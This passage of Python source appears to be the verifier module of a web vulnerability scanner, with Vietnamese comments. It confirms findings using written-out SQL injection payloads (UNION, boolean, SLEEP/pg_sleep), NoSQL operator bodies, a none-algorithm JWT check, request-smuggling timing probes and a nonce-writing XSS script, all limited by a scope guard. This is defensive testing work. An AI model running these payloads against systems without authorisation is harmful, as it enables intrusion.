                finding.evidence = f"Host header injection: Location dựng từ header {name} ta gửi"
                return "verified"
            body = _body(response)
            trong_url = re.search(r"(?:https?:)?//[^\s\"'<>]{0,200}?" + re.escape(marker),
                                  body, re.I)
            if trong_url:
                i = trong_url.start()
                finding.verification = {"oracle": "host-reflection", "header": name,
                                        "where": "url-in-body",
                                        "snippet": body[max(0, i - 80):i + 120]}
                finding.evidence = (
                    f"Host header injection: máy chủ dựng URL tuyệt đối từ header {name} ta gửi"
                )
                return "verified"
            if marker in body and phan_chieu_tho is None:
                j = body.index(marker)
                phan_chieu_tho = {"oracle": "host-echoed-outside-url", "header": name,
                                  "snippet": body[max(0, j - 80):j + 120]}
        if phan_chieu_tho is not None:
            # Có phản chiếu nhưng KHÔNG nằm trong URL nào → mới là quan sát, chưa phải
            # khai thác: cùng lập luận với wildcard CORS ở lỗi #56.
            finding.verification = phan_chieu_tho
            finding.evidence = (
                "Host header được in lại trong trang nhưng KHÔNG nằm trong URL nào — "
                "chưa chứng minh đầu độc được link hay cache"
            )
            return "observed"
        return "unconfirmed"

    def _verify_jwt(self, finding: Finding, ip: InjectionPoint) -> str:
        forged = self._request(ip, finding.payload); invalid = self._request(ip, "invalid.jwt.token")
        if forged.status_code < 400 and invalid.status_code >= 400:
            finding.verification = {"oracle": "none-alg-bypass"}; return "verified"
        return "unconfirmed"

    def _verify_nosqli(self, finding: Finding, ip: InjectionPoint) -> str:
        # Bề mặt THÂN JSON: cặp true/false là object toán tử hợp lệ (không phải
        # [$ne]= theo-param, cái đó làm thân JSON vỡ). So độ dài để tìm boolean-
        # differential — field-level $ne/$eq, rồi whole-body $where return true/false.
        if ip.is_body_point:
            nonce = f"wp-{secrets.token_hex(6)}"
            cookies = self.session.cookies if self.session else None
            headers = {"Content-Type": ip.content_type or "application/json"}
            if self.session and self.session.headers:
                headers.update(self.session.headers)

            def _send(body_str: str):
                return self.guard.request(ip.method, ip.url, content=body_str.encode("utf-8"),
                                          headers=headers, cookies=cookies)

            pairs = [
                ("field-ne-eq",
                 json_operator_body(ip.body, f'{{"$ne":"{nonce}"}}'),     # khớp gần hết
                 json_operator_body(ip.body, f'{{"$eq":"{nonce}"}}')),    # khớp 0
                ("where-true-false",
                 '{"$where":"return true"}', '{"$where":"return false"}'),
            ]
            for oracle, true_body, false_body in pairs:
                t, f = _send(true_body), _send(false_body)
                if (t.status_code < 400
                        and not _SQL_ENGINE_RE.search(_body(t))
                        and not _SQL_ERROR_RE.search(_body(t))
                        and len(_body(t)) > len(_body(f)) + 50):
                    finding.verification = {"oracle": f"boolean-differential:{oracle}"}
                    finding.evidence = "NoSQL: toán tử true/false tạo khác biệt ổn định trong phản hồi"
                    return "verified"
            return "unconfirmed"

        # Bề mặt theo-param: 3 trạng thái — giá trị thường, [$ne]= (match-all, nới rộng),
        # [$eq]=<nonce> (match-none, rỗng). Oracle CŨ chỉ cần len([$ne]) > len([$eq])+50
        # → mọi app PHP cũng đổi phản hồi khi param thành mảng (DVWA/MySQL bị báo NoSQL
        # oan). Chỉ kết luận khi toán tử THẬT SỰ được diễn giải: backend KHÔNG phải SQL/PHP,
        # match-all rộng hơn match-none ỔN ĐỊNH, và input có TÁC ĐỘNG lên trang.
        nonce = f"wp-{secrets.token_hex(6)}"
        reps = max(2, self.boolean_repetitions)
        normal_body = _body(self._request(ip, ip.params.get(ip.param, "1")))
        ne_bodies: list[str] = []
        eq_bodies: list[str] = []
        ctl_bodies: list[str] = []
        for _ in range(reps):
            ne = self._request(ip, "[$ne]=")
            eq = self._request(ip, f"[$eq]={nonce}")
            ctl = self._request(ip, "[wpzz]=")   # khóa ngoặc KHÔNG phải toán tử Mongo
            ne_body = _body(ne)
            if (ne.status_code >= 400
                    or _SQL_ENGINE_RE.search(ne_body)
                    or _SQL_ERROR_RE.search(ne_body)
                    or _PHP_ARRAY_RE.search(ne_body)):
                return "unconfirmed"          # backend SQL/PHP, không phải toán tử NoSQL
            ne_bodies.append(ne_body)
            eq_bodies.append(_body(eq))
            ctl_bodies.append(_body(ctl))
        # $ne (match-all) phải rộng hơn $eq=nonce (match-none) — nhưng CHỪNG ĐÓ CHƯA ĐỦ:
        # PHP array-hoá MỌI khóa ngoặc như nhau nên [$ne]= cũng khác baseline (DVWA 7 FP
        # 27/12). Đòi thêm: $ne phải rộng hơn hẳn khóa-ngoặc-bịa [wpzz]= — tức toán tử THẬT
        # SỰ được Mongo diễn giải, chứ không phải PHP chỉ coi param thành mảng. Nếu $ne ~
        # [wpzz] thì là PHP-array → loại.
        broadened = all(len(n) > len(e) + 50 for n, e in zip(ne_bodies, eq_bodies))
        operator_interpreted = all(len(n) > len(c) + 50 for n, c in zip(ne_bodies, ctl_bodies))
        stable = all(_similarity(ne_bodies[0], n) >= 0.90 for n in ne_bodies[1:])
        reacts = (any(abs(len(n) - len(normal_body)) > 50 for n in ne_bodies)
                  or any(abs(len(e) - len(normal_body)) > 50 for e in eq_bodies))
        if broadened and operator_interpreted and stable and reacts:
            finding.verification = {"oracle": "operator-differential:ne-vs-eq", "repetitions": reps}
            return "verified"
        return "unconfirmed"

    def _verify_deserialization(self, finding: Finding, ip: InjectionPoint) -> str:
        if self.oob_listener:
            token = f"WPOOB_{secrets.token_hex(8)}"; self._request(ip, f"WPOOB benign {token}"); time.sleep(3)
            if self.oob_listener.has_token(token):
                finding.verification = {"oracle": "oob-callback", "token": token}; return "verified"
        finding.verification = {"oracle": "error-signature-only"}; return "unconfirmed"

    def _verify_http_smuggling(self, finding: Finding, ip: InjectionPoint) -> str:
        """Oracle so sánh CẶP: probe framing mơ hồ phải chậm TRONG KHI request thường nhanh.

        Bản cũ chỉ đếm "2/3 lần chậm quá 5 giây" mà không có mẫu đối chứng nào. Hai cách
        nó gán verified oan (đều đã xảy ra thật, xem lỗi #50 và #51):
          - cả máy chủ đang khựng (4 luồng quét dùng chung một PHPSESSID, PHP khoá file
            session theo từng request) → MỌI request đều chậm, không riêng probe;
          - chính ta ngủ chờ retry — timeout retry chờ tới 12 giây (#49) nằm trọn trong
            cửa sổ đo → "thời gian trôi qua" là giấc ngủ của ta, không phải của máy chủ.
        Nên mỗi probe được kẹp cặp với một POST thường tới cùng URL: chỉ tính là chậm khi
        probe chậm MÀ request thường ngay cạnh vẫn nhanh.
        """
        slow_threshold = 5.0
        slow = 0
        probe_samples: list[float] = []
        control_samples: list[float] = []
        for _ in range(3):
            started = time.monotonic()
            try:
                self.guard.request("POST", ip.url, content=b"0\r\n\r\n",
                                   headers={"Content-Length": "0", "Transfer-Encoding": "chunked"})
            except Exception:
                pass
            probe_elapsed = time.monotonic() - started
            # Đối chứng: POST hợp lệ, KHÔNG mơ hồ khung tin, tới đúng URL đó.
            started = time.monotonic()
            try:
                self.guard.request("POST", ip.url, content=b"",
                                   headers={"Content-Length": "0"})
            except Exception:
                pass
            control_elapsed = time.monotonic() - started
            probe_samples.append(probe_elapsed)
            control_samples.append(control_elapsed)
            if probe_elapsed > slow_threshold and control_elapsed <= slow_threshold:
                slow += 1
        if slow >= 2 and max(control_samples) <= slow_threshold:
            finding.verification = {
                "oracle": "timing-differential-vs-paired-control",
                "slow_count": slow,
                "threshold_seconds": slow_threshold,
                "probe_samples": probe_samples,
                "control_samples": control_samples,
            }
            return "verified"
        return "unconfirmed"

    def _verify_websocket(self, finding: Finding, ip: InjectionPoint) -> str:
        if finding.status == "observed":
            finding.verification = {"oracle": "upgrade-observed"}; return "observed"
        return "unconfirmed"

    def _verify_sqli(self, finding: Finding, ip: InjectionPoint) -> str:
        union = self._verify_sqli_union(ip)
        if union is not None:
            finding.verification = union
            finding.evidence = "SQLi union marker xuất hiện nguyên vẹn trong response"
            return "verified"

        boolean = self._verify_sqli_boolean(ip)
        if boolean is not None:
            finding.verification = boolean
            finding.evidence = "SQLi boolean tạo khác biệt ổn định giữa điều kiện true và false"
            return "verified"

        if self.enable_time_based:
            timed = self._verify_sqli_time(ip)
            if timed is not None:
                finding.verification = timed
                finding.evidence = "SQLi time-based tạo độ trễ ổn định theo payload"
                return "verified"

        finding.verification = {
            "method": "union-then-boolean",
            "oracle": "no-confirming-signal",
        }
        return "unconfirmed"

    _UNION_TEMPLATES = (
        "' UNION SELECT {cols}-- ",
        "' UNION SELECT {cols}#",
        "' UNION ALL SELECT {cols}-- ",
        '" UNION SELECT {cols}-- ',
        "') UNION SELECT {cols}-- ",
    )

    def _verify_sqli_union(self, ip: InjectionPoint) -> dict | None:
        nonce = f"WPUNION_{secrets.token_hex(8)}"
        for columns in range(1, self.max_union_columns + 1):
            for marker_pos in range(columns):
                cols = ",".join(
                    f"'{nonce}'" if i == marker_pos else "NULL"
                    for i in range(columns)
                )
                for template in self._UNION_TEMPLATES:
                    payload = template.format(cols=cols)
                    response = self._request(ip, payload)
                    # UNION chạy được thì ứng dụng trả trang bình thường kèm dữ liệu.
                    # Marker nằm trong trang lỗi 4xx/5xx là do WEB SERVER in lại đường
                    # dẫn (vd trang chuyển hướng → 404 của Apache), không phải SQL.
                    if response.status_code != 200:
                        continue
                    body = _body(response)
                    # ... và nonce nằm trong THÔNG BÁO LỖI SQL (câu truy vấn bị in lại
                    # kèm lỗi cú pháp) cũng KHÔNG phải UNION chạy — là phản chiếu trong
                    # lỗi. bWAPP trả HTTP 200 kèm lỗi inline nên lọt qua check status.
                    if _SQL_ERROR_RE.search(body):
                        continue
                    if marker_beyond_echo(body, nonce, payload):
                        return {
                            "method": "union-marker",
                            "oracle": "unique-marker-in-response",
                            "columns": columns,
                            "marker_position": marker_pos,
                            "template": template,
                            "nonce": nonce,
                            "status_code": response.status_code,
                        }
        return None

    def _verify_sqli_time(self, ip: InjectionPoint) -> dict | None:
        """Oracle time-based, NỐI TIẾP giữa các luồng để mẫu kẹp không bị nhiễu (#61).

        Giữ `_TIME_BASED_LOCK` suốt một lần đo: trong cửa sổ đo của điểm tiêm này,
        không luồng verify nào khác được chạy một SLEEP song song làm khựng phiên dùng
        chung. Nhờ vậy vòng xác nhận kiểu-kẹp (#50) phân biệt đúng 'độ trễ do payload
        này' với 'cả server đang khựng vì lý do ngoại lai'."""
        with _TIME_BASED_LOCK:
            return self._verify_sqli_time_impl(ip)

    def _verify_sqli_time_impl(self, ip: InjectionPoint) -> dict | None:
        """Thân đo thời gian thực sự. KHÔNG gọi trực tiếp — qua `_verify_sqli_time`
        để được nối tiếp bằng khoá (#61).

        Payload SLEEP được build nội bộ, KHÔNG đi qua payloads.safety_filter()
        (filter đó chặn SLEEP có chủ đích — xem ghi chú trong payloads.py).
        """
        benign = ip.params.get(ip.param, "")
        n = int(self.time_delay)
        num = _numeric_seed(benign)
        # Hai HỌ ngữ cảnh tiêm, không chỉ một. Bản cũ chỉ có biến thể mở đầu bằng dấu
        # nháy `'`, nên bỏ sót mọi điểm tiêm DẠNG SỐ — tham số nằm trong truy vấn không
        # có dấu nháy bao quanh (`... WHERE id = $x`). Đo 27/12 trên chính DVWA mức
        # medium: `1' AND SLEEP(2)-- ` không trễ (0,010s) vì medium thoát dấu nháy,
        # nhưng `1 AND SLEEP(2)` trễ đúng 2,01s → SQLi THẬT bị bỏ sót chỉ vì thiếu biến
        # thể số. Xem lỗi #59. Dấu `#` là biến thể chú thích thứ hai của MySQL.
        #
        # Biến thể SỐ phải có TOÁN HẠNG TRÁI hợp lệ (xem lỗi #60): giá trị gốc của tham
        # số thường RỖNG trên form (DVWA gửi `id=`), nên `{benign} AND SLEEP` thành
        # ` AND SLEEP` → `WHERE id =  AND SLEEP` → lỗi cú pháp, không bao giờ trễ. Dùng
        # `_numeric_seed`: giữ giá trị gốc nếu là số, không thì thay bằng `1`.
        candidates = (
            f"{benign}' AND SLEEP({n})-- ",
            f"{benign}' AND pg_sleep({n})-- ",
            f"{num} AND SLEEP({n})-- ",       # dạng số, chú thích --
            f"{num} AND SLEEP({n})#",         # dạng số, chú thích #
            f"{num} AND pg_sleep({n})-- ",
        )

        def _do(value: str) -> float:
            start = time.monotonic()
            self._request(ip, value)
            return time.monotonic() - start

        baseline_samples: list[float] = [_do(benign) for _ in range(self.time_repetitions)]

        # Ngưỡng: độ trễ quan sát phải nằm trong BIÊN hợp lý quanh sleep đã tiêm.
        # - sàn: ít nhất ~0.6×sleep (giữ như cũ) để bỏ nhiễu nhỏ.
        # - trần: không vượt sleep + biên; một mẫu 98s khi tiêm SLEEP(2) là server
        #   stall/nhiễu mạng, KHÔNG phải tác dụng của SLEEP → loại.
        delta_floor = max(1.0, self.time_delay * 0.6)
        delta_ceiling = self.time_delay + max(2.0, self.time_delay)
        max_baseline = max(baseline_samples)
        for payload in candidates:
            samples: list[float] = []
            for _ in range(self.time_repetitions):
                samples.append(_do(payload))
            # Dùng MIN mẫu payload so MAX mẫu baseline: mẫu payload NHANH NHẤT vẫn phải
            # trễ hơn baseline CHẬM NHẤT → MỌI lần tiêm đều trễ (ổn định), một outlier
            # đơn lẻ (vd 98s) không kéo kết luận lên như khi dùng trung bình.
            observed = min(samples) - max_baseline
            if not (delta_floor <= observed <= delta_ceiling):
                continue
            # ---- Vòng XÁC NHẬN: loại độ trễ do CHÍNH ta gây ra ------------------
            # Phép đo trên giả định "thời gian trôi qua = thời gian server xử lý request
            # CỦA TA". Giả định đó SAI khi quét song song: 4 luồng dùng chung một
            # PHPSESSID, mà PHP khoá file session theo từng request — nên một luồng khác
            # đang chạy SLEEP(2) thật sẽ làm MỌI request còn lại đứng đúng ~2 giây.
            # Đo 27/12 trên DVWA: `POST /security.php` (chỉ đặt cookie, không có SQL)
            # chậm 2007ms 344 lần, `/upload/` 142 lần → oracle cũ gán verified oan cho
            # `/vulnerabilities/csp/?include` vốn không hề truy vấn SQL.
            # Cách loại: kẹp mỗi mẫu payload giữa HAI request vô hại. Nếu độ trễ là do
            # payload thì hai mẫu kẹp phải NHANH; nếu do cả server đang khựng thì chúng
            # cũng chậm theo. Vòng này chỉ chạy khi vòng rẻ ở trên đã nghi ngờ.
            confirm_payload: list[float] = []
            confirm_control: list[float] = []
            for _ in range(self.time_repetitions):
                before = _do(benign)
                t_payload = _do(payload)
                after = _do(benign)
                confirm_payload.append(t_payload)
                confirm_control.append(max(before, after))
            # (a) Không mẫu kẹp nào được chậm — chậm nghĩa là cả server đang khựng.
            if max(confirm_control) >= delta_floor:
                continue
            # (b) MỌI lần tiêm đều phải trễ hơn mẫu kẹp của chính nó, trong biên.
            deltas = [p - c for p, c in zip(confirm_payload, confirm_control)]
            if not all(delta_floor <= d <= delta_ceiling for d in deltas):
                continue
            return {
                "method": "time-based",
                "oracle": "stable-delay-beyond-paired-control",
                "delay_seconds": self.time_delay,
                "observed_min_delta": min(deltas),
                "baseline_samples": baseline_samples,
                "payload_samples": samples,
                "confirm_payload_samples": confirm_payload,
                "confirm_control_samples": confirm_control,
            }
        return None

    def _verify_sqli_boolean(self, ip: InjectionPoint) -> dict | None:
        benign = ip.params.get(ip.param, "")
        # Cùng lý do với oracle time-based (#59): thử cả họ NHÁY lẫn họ SỐ. Điểm tiêm
        # dạng số (`... WHERE id = $x`) không có dấu nháy bao quanh nên biến thể `'`
        # không bao giờ ăn. Mỗi phần tử là cặp (payload đúng, payload sai).
        num = _numeric_seed(benign)   # toán hạng trái hợp lệ cho ngữ cảnh số, xem #60
        families = (
            (f"{benign}' AND 1=1-- ", f"{benign}' AND 1=2-- "),
            (f"{num} AND 1=1-- ", f"{num} AND 1=2-- "),
            (f"{num} AND 1=1#", f"{num} AND 1=2#"),
        )
        for true_payload, false_payload in families:
            true_values: list[str] = []
            false_values: list[str] = []
            for _ in range(self.boolean_repetitions):
                true_values.append(_body(self._request(ip, true_payload)))
                false_values.append(_body(self._request(ip, false_payload)))

            differences = [_similarity(t, f) for t, f in zip(true_values, false_values)]
            stable_difference = all(value < 0.90 for value in differences)
            stable_true = all(_similarity(true_values[0], value) >= 0.90 for value in true_values[1:])
            if stable_difference and stable_true:
                return {
                    "method": "boolean-differential",
                    "oracle": "stable-true-false-response-difference",
                    "repetitions": self.boolean_repetitions,
                    "similarity_true_false": differences,
                    "true_payload": true_payload,
                }
        return None

    def _prime_browser_cookies(self, driver, url: str) -> None:
        """Nạp cookie session vào driver để browser truy cập trang đã đăng nhập.

        Selenium chỉ add_cookie được sau khi đã ở đúng domain, nên phải mở origin
        (trang rỗng, nhanh) trước rồi mới set cookie. Chỉ trong scope. Lỗi khi set
        một cookie không được làm hỏng cả bước verify.
        """
        if not self.session or not self.session.cookies:
            return
        parts = httpx.URL(url)
        origin = f"{parts.scheme}://{parts.host}" + (f":{parts.port}" if parts.port else "")
        if not self.guard.is_in_scope(origin + "/"):
            return
        try:
            driver.get(origin + "/favicon.ico")  # tải nhẹ để thiết lập domain cho add_cookie
        except Exception:
            logger.debug("Không mở được origin để nạp cookie", exc_info=True)
            return
        for name, value in self.session.cookies.items():
            try:
                driver.add_cookie({"name": name, "value": str(value), "path": "/"})
            except Exception:
                logger.debug("Không set được cookie %s vào browser", name, exc_info=True)

    def _verify_xss(self, finding: Finding, ip: InjectionPoint) -> str:
        nonce = f"WPXSS_{secrets.token_hex(8)}"
        payload = (
            "<script>window.__webproof_xss_nonce="
            + repr(nonce)
            + "</script>"
        )
        browser_url = _browser_url(ip, payload)
        if not self.guard.is_in_scope(browser_url):
            # Selenium is a second HTTP stack, so validate its initial URL
            # explicitly before handing it to the driver.
            finding.verification = {
                "method": "browser-exec",
                "oracle": "browser-url-out-of-scope",
            }
            return "unconfirmed"
        driver = None
        try:
            driver = self.browser_factory()
            # Browser là HTTP stack riêng với cookie jar rỗng → trang cần auth sẽ bị đá
            # về login và nonce không bao giờ chạy. Bơm cookie session vào driver trước.
            self._prime_browser_cookies(driver, ip.url)
            if ip.method.upper() == "GET":
                driver.get(browser_url)
            elif ip.method.upper() == "POST":
                driver.get(ip.url)
                field = driver.find_element("name", ip.param)
                tag = (getattr(field, "tag_name", "") or "").lower()
                if tag and tag not in ("input", "textarea"):
                    # <select>/radio/checkbox... không nhận payload script dạng text →
                    # không verify được qua form này (tránh InvalidElementStateException).
                    finding.verification = {
                        "method": "browser-exec",
                        "oracle": "field-not-fillable",
                        "tag": tag,
                    }
                    return "unconfirmed"
                # Điền các ô CÒN LẠI của form bằng giá trị mồi đã thu lúc quét: trang
                # bắt nhập đủ sẽ từ chối ngay nếu để trống, và verifier kết luận nhầm
                # là "không chạy được" dù lỗ hổng có thật.
                companions = {k: v for k, v in ip.params.items() if k != ip.param and v}
                if companions:
                    try:
                        driver.execute_script(
                            "var d=arguments[0];"
                            "for (var k in d) {var e=document.getElementsByName(k)[0];"
                            " if (e && !e.value) {e.value=d[k];}}",
                            companions,
                        )
                    except Exception:
                        logger.debug("Không điền được các ô còn lại của form", exc_info=True)
                try:
                    field.clear()
                    field.send_keys(payload)
                    field.submit()
                except Exception:
                    # Field hidden/readonly/không interactable → send_keys ném
                    # InvalidElementStateException. Fallback: set value qua JS rồi submit form.
                    driver.execute_script(
                        "var el=arguments[0]; el.value=arguments[1];"
                        " if(el.form){el.form.submit();}",
                        field, payload,
                    )
            else:
                finding.verification = {
                    "method": "browser-exec",
                    "oracle": "unsupported-method",
                }
                return "unconfirmed"
            observed = driver.execute_script("return window.__webproof_xss_nonce")
        except Exception as exc:
            logger.warning("XSS browser verifier không chạy được: %s", type(exc).__name__)
            finding.verification = {
                "method": "browser-exec",
                "oracle": "browser-error",
                "error": type(exc).__name__,
            }
            return "unconfirmed"
        finally:
            if driver is not None:
                try:
                    driver.quit()
                except Exception:
                    logger.debug("Không đóng được browser driver", exc_info=True)

        if observed == nonce:
            finding.payload = payload
            finding.verification = {
                "method": "browser-exec",
                "oracle": "window-nonce-equals",
                "nonce": nonce,
            }
            finding.evidence = "JavaScript thực thi và ghi đúng nonce vào window"
            return "verified"

        finding.verification = {
            "method": "browser-exec",
            "oracle": "window-nonce-missing-or-mismatch",
            "nonce": nonce,
        }
        return "unconfirmed"


def verify(finding: Finding, ip: InjectionPoint, guard: ScopeGuard, **kwargs) -> str:
    """Hàm tiện ích tương thích với interface của Verifier."""
    return Verifier(guard, **kwargs).verify(finding, ip)

